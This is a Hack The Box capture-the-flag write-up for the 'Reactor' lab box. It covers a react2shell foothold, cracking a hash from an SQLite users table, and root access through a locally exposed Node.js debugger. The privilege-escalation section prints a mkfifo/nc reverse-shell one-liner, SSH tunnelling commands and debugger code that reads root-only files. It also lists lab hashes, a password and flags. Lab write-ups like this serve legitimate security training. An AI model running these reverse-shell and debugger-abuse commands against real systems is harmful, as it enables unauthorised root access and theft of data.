---
title: Reactor
lang: en
section: writeups
summary: React2Shell, a cracked hash and an exposed Node.js debugger.
event: Linux, easy
discipline: Hack The Box
---

## Enumeration

Initial nmap scan revealed two open ports: 22 (SSH) and 3000 (web app).
Browsing to port 3000 revealed CORE MONITORING SYSTEM v3.2.1 with possible usernames found through website enumeration: Marcus Kim, James Thomson, Dr. Elena Rodriguez. React was found through wappalyzer.

## Initial Foothold

Searched Metasploit for react and found the react2shell exploit, which gave an initial shell as the node user:

```text
uid=999(node) gid=988(node) groups=988(node)
```

Two users were identified on the box: engineer and node.

## Lateral Movement: node to engineer

Ran linpeas which revealed a .env file and a database path among other things:

```text
SENSOR_API_KEY=rw_sk_7f8a9b2c3d4e5f6g7h8i9j0k
DB_PATH=/opt/reactor-app/reactor.db
```

Queried the SQLite database directly:

```text
sqlite3 /opt/reactor-app/reactor.db
.tables
SELECT * FROM users;
```

Results:

```text
1|admin|a203b22191d744a4e70ada5c101b17b8|administrator|admin@reactor.htb
2|engineer|39d97110eafe2a9a68639812cd271e8e|operator|engineer@reactor.htb
```

Cracked the engineer hash → password: `reactor1`

SSH'd in as engineer and grabbed the user flag

**User flag:** `364500fae52fe73e04371c4aadb3e0fa`

## Privilege Escalation: engineer to root

Ran ss -tlnp and spotted port 9229 (Node.js V8 inspector) listening locally. Confirmed it was running as root:

```bash
ps aux | grep 9229
# root  1418  /usr/bin/node --inspect=127.0.0.1:9229 /opt/uptime-monitor/worker.js
```

Set up SSH port forwarding from Kali to reach the inspector, plus a reverse tunnel so the root process could call back:

```bash
ssh -L 9229:127.0.0.1:9229 -R 4444:127.0.0.1:4444 engineer@10.129.27.244
```

Connected to the Node debugger:

```bash
node inspect 127.0.0.1:9229
```

Set up an nc listener on port 4444, created a named pipe on the target, then triggered a reverse shell through the debugger:

```js
exec('process.mainModule.require("child_process").exec("rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 127.0.0.1 4444 >/tmp/f")')
```

![Reverse shell through the Node debugger](/assets/img/htb-reactor/01.png)

The shell connected back but was too slow to use interactively due to the SSH tunnel and pipe overhead. Instead, read the root flag directly from the debugger using Node's fs module:

```js
exec('process.mainModule.require("fs").readFileSync("/root/root.txt","utf8")')
```

![Reading root.txt from the debugger](/assets/img/htb-reactor/02.png)

**Root flag:** `6baabe6d2cd5da33f928d9ddd121d98a`
